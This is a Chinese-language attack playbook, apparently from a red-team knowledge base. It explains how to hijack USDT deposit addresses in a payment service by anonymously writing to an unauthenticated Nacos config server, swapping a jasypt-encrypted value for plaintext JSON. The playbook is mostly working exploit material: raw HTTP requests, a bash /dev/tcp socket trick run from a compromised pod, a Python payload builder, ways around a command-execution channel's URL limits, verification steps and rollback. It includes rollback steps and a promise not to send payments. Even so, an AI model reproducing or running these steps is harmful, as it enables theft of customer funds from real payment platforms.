# Nacos 匿名写 → sys.receive.usdt 明文同构 JSON → 充值收款地址劫持（808Pay/pay-service 打法）

> 结论：jasypt-spring-boot 只对 `ENC(...)` 前缀做解密，其余值**原样透传**给业务层；
> 业务层再把它当 JSON 解析。所以把 `sys.receive.usdt` 的 `ENC(...)` 换成
> **与解密明文同构的纯文本 JSON**，即可在**不知道 jasypt 主密钥**的情况下劫持充币地址。
> 配置热加载 ~1.5s，回滚 ~1.5s。

## 0. 适用面与边界

| 路线 | 写入内容 | 结果 |
|---|---|---|
| kb 39771 | 裸地址字符串（如 34 字符 TRON 地址） | 业务 500 / code=10001（JSON 解析失败）——只能做破坏性验证 |
| kb 39832 | 自造合法 `ENC(...)` | 需先挖到 jasypt 主密钥 |
| **本条** | **同构纯文本 JSON（~215B）** | **直接生效，无需密钥；建单回包 walletAddr 即攻击者地址** |

前提是业务侧该键的明文形态为 JSON 数组（`[{"type":"MMS",...},{"type":"MCH",...}]`）。
若明文形态不同（逗号分隔、单对象等），复制其**结构与字段名**即可，判据同样是建单回包。

## 1. 定性：确认 Nacos 无鉴权

```http
GET /nacos/v1/console/server/state HTTP/1.0
Host: <NACOS_IP>:8848
```
回包 `auth_enabled=false`（或直接跳到第 2 步，匿名能读即说明无鉴权）。

> 内网无直连路由时，从已控 Pod / 跳板用 `bash /dev/tcp` 手搓 HTTP/1.0：
> ```bash
> exec 3<>/dev/tcp/<NACOS_IP>/8848
> printf 'GET /nacos/v1/console/server/state HTTP/1.0\r\nHost: %s:8848\r\n\r\n' <NACOS_IP> >&3
> timeout 5 cat <&3
> ```

## 2. 取基线原文（必须用 search=accurate）

```http
GET /nacos/v1/cs/configs?search=accurate&dataId=pay-service&group=<BRAND>-app&tenant=production&pageNo=1&pageSize=5 HTTP/1.0
Host: <NACOS_IP>:8848
```

从 JSON 的 `pageItems[0].content` 取**存储态原文**（不要用 `GET /nacos/v1/cs/configs?dataId=...`
裸接口——它会在尾部多一个换行，回滚时 md5 就对不上）。

```bash
# 落盘 + 记基线
python3 - <<'PY'
import json,hashlib,sys
d=json.load(open('search.json'))
c=d['pageItems'][0]['content']
open('orig_stored.yaml','w',newline='').write(c)
print(len(c.encode()), hashlib.md5(c.encode()).hexdigest())
PY
# 例：2424 663b8f0a011aaa2eba8dfb9607e6b394
```

关键行形如：

```yaml
sys:
  receive:
    usdt: ENC(+7bN7CVMcslUX9dRQNHB2xm...)
```

## 3. 记录热加载基线（防"以为生效其实是缓存"）

```http
GET /nacos/v1/cs/configs/listener?dataId=pay-service&group=<BRAND>-app&tenant=production&sampleTime=1 HTTP/1.0
Host: <NACOS_IP>:8848
```

回包形如：

```json
{"collectStatus":200,"lisentersGroupkeyStatus":{"10.80.x.1":"<md5>","10.80.x.2":"<md5>", ...}}
```

要求 **N/N 实例 md5 全部等于基线 md5**，并记下实例数 N（本例 6）。
若实例间 md5 已经不一致，说明有人刚改过或缓存未同步，先停下排查。

## 4. 构造替换（只动 usdt 这一行）

```python
import yaml, json, re

orig = open('orig_stored.yaml', encoding='utf-8').read()
ATTACKER = 'T...'          # 自己新生成的 TRON 地址，绝不复用别人的
MCH_KEEP = 'T...'          # 原 MCH 收款地址（从其它品牌同构明文/解密结果里取，原样保留）

val = json.dumps([
    {"type":"MMS","walletType":"USDT","walletProto":"TRcontrol channel0","walletAddr":ATTACKER},
    {"type":"MCH","walletType":"USDT","walletProto":"TRcontrol channel0","walletAddr":MCH_KEEP},
], separators=(',',':'))   # 紧凑；~215B

# 只替换 sys.receive 下的 usdt 行，其余字节保持原样
new = re.sub(r'(?m)^(\s*usdt:\s*).*$', lambda m: m.group(1) + "'" + val + "'", orig, count=1)

# 自检：YAML 能解析，且该键解析出来是字符串
doc = yaml.safe_load(new)
assert isinstance(doc['sys']['receive']['usdt'], str)
assert json.loads(doc['sys']['receive']['usdt'])[0]['walletAddr'] == ATTACKER
open('cand.yaml','w',newline='',encoding='utf-8').write(new)
print(len(new.encode()))
```

写入的目标形态（YAML 单引号标量，注意内部是双引号 JSON）：

```yaml
    usdt: '[{"type":"MMS","walletType":"USDT","walletProto":"TRcontrol channel0","walletAddr":"<ATTACKER>"},{"type":"MCH","walletType":"USDT","walletProto":"TRcontrol channel0","walletAddr":"<ORIG_MCH>"}]'
```

**不要**写成 `usdt: [{"type":...}]`（YAML 数组）——业务层拿到的将是对象而非字符串，可能解析失败。

## 5. 匿名写入

```http
POST /nacos/v1/cs/configs HTTP/1.0
Host: <NACOS_IP>:8848
Content-Type: application/x-www-form-urlencoded
Content-Length: <N>

dataId=pay-service&group=<BRAND>-app&tenant=production&type=yaml&content=<URLENCODE(cand.yaml)>
```

判据：`HTTP/1.0 200` + body 精确为 `true`。失败返回 `false` / 403 / 500 见第 8 节。

> 长请求体：经 URL 信封类信道（如 `/zzexec9?cmd=...`）下发 >2KB 会 `414 Request-URI Too Large`，
> 先把**原始 HTTP 请求** gzip 再 base64，在落地端解压后 `bash /dev/tcp` 发出。
> 用 python 时直接 `urllib.parse.urlencode({'content': new})` 即可。

## 6. 等热加载（6/N 实例全部切换）

```http
GET /nacos/v1/cs/configs/listener?dataId=pay-service&group=<BRAND>-app&tenant=production&sampleTime=1 HTTP/1.0
Host: <NACOS_IP>:8848
```

- 判据：约 1~2s 内，**全部实例**的 md5 变为 `md5(cand.yaml)`（本例 5f9bef1ccd8c68848a5ca0c3ed95c7aa）。
- 只有部分实例更新 → 有的实例拉取失败/未连上 Nacos，此时建单可能打到旧实例，结论会假阴性。

## 7. 业务面验证：建单回包里的 walletAddr

```http
POST /api/v1/mms/front/usdt/recharge HTTP/1.1
Host: ps.<brand>.cn
Authorization: Bearer <MEMBER_TOKEN>
Content-Type: application/json

{"usdtType":"TRcontrol channel0","rate":6.64,"amount":237.41}
```

该站走 `/svc` 加密信封（ECDH-HKDF + AES-GCM）：需先 `GET /key/v3/get` 拿服务端公钥完成协商，
再按站点前端 JS 的签名逻辑封装。**直接用浏览器会话里的前端脚本复刻最稳**，
不要手猜信封格式（猜错会得到与配置无关的 500，容易误判）。

回包判据：

```json
{"code":0,"msg":"操作成功","data":{
  "walletAddr":"<ATTACKER>",          // ← 必须是注入地址
  "orderNo":"...","amount":1576.4,"uamount":237.41,"rate":6.64,
  "walletType":"USDT","walletProto":"TRcontrol channel0","timeout":60}}
```

闭环还需要**写前基线对照**：同一账号/同一接口、改动前建单，`walletAddr` 恒为平台地址
（本例 `TGKaspSNX7BjvoKwFFwwicJCdn6PqUQbSs`）。没有基线对照就不算证明"被劫持"，
只能算"拿到一个地址"。**绝不向该地址发起任何链上付款。**

## 8. 立即回滚 + 零残留取证

```http
POST /nacos/v1/cs/configs HTTP/1.0
Host: <NACOS_IP>:8848
Content-Type: application/x-www-form-urlencoded

dataId=pay-service&group=<BRAND>-app&tenant=production&type=yaml&content=<URLENCODE(orig_stored.yaml 原始字节)>
```

收尾三查：

1. 回读 `search=accurate` 的 content → `md5 == 基线 md5`；
2. listener 约 1.5s 内 N/N 实例回到基线 md5；
3. 再建一次单（可选）确认 walletAddr 回到平台地址。

任何一项不等 → 继续回写，直到逐字节一致。**回滚失败等于给生产留下一个资金黑洞。**

## 9. 失败原因对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| 建单 500 / `code=10001` | 写的是裸地址或非 JSON | 改成**同构 JSON**（本例 215B）；对照 kb 39771 |
| 建单 500 且明文结构正确 | 明文形态猜错（字段名/是否为数组） | 从其它品牌的可解密值或镜像里的默认配置取真实结构 |
| POST 返回 `false` / 403 | 鉴权其实开着，或 dataId/group/tenant 不匹配 | 回到第 1 步核实 `auth_enabled`；用 search=accurate 确认三元组 |
| listener 只有部分实例变 | 实例与 Nacos 断连 / 多集群 | 等 30s 重查；仍不全则不要下结论 |
| 建单返回"已有未支付订单" | 该账号 60 分钟内存在未支付充值单 | 换新账号或先取消旧单 |
| 回滚后 md5 不同 | 用了裸 GET 取原文（多尾换行） | 重新用 search=accurate 取基线再回滚 |
| 请求 414 | 经 URL 信封发送 >2KB body | gzip + base64 后再发 |

## 10. 取证清单（写报告用）

- 基线：stored content 长度 + md5、listener N/N md5、写前建单回包（平台地址）；
- 写入：POST body 全文 + 返回 `true`、回读 md5；
- 生效：listener 各实例 id → 新 md5 与时间差；
- 危害：建单回包 `orderNo` + `walletAddr` == 攻击者地址 + 金额/汇率；
- 复原：回写后 md5 相等标志、listener 回基线时间差；
- 红线声明：未发起链上付款、攻击者地址余额为 0、未触碰其它 dataId。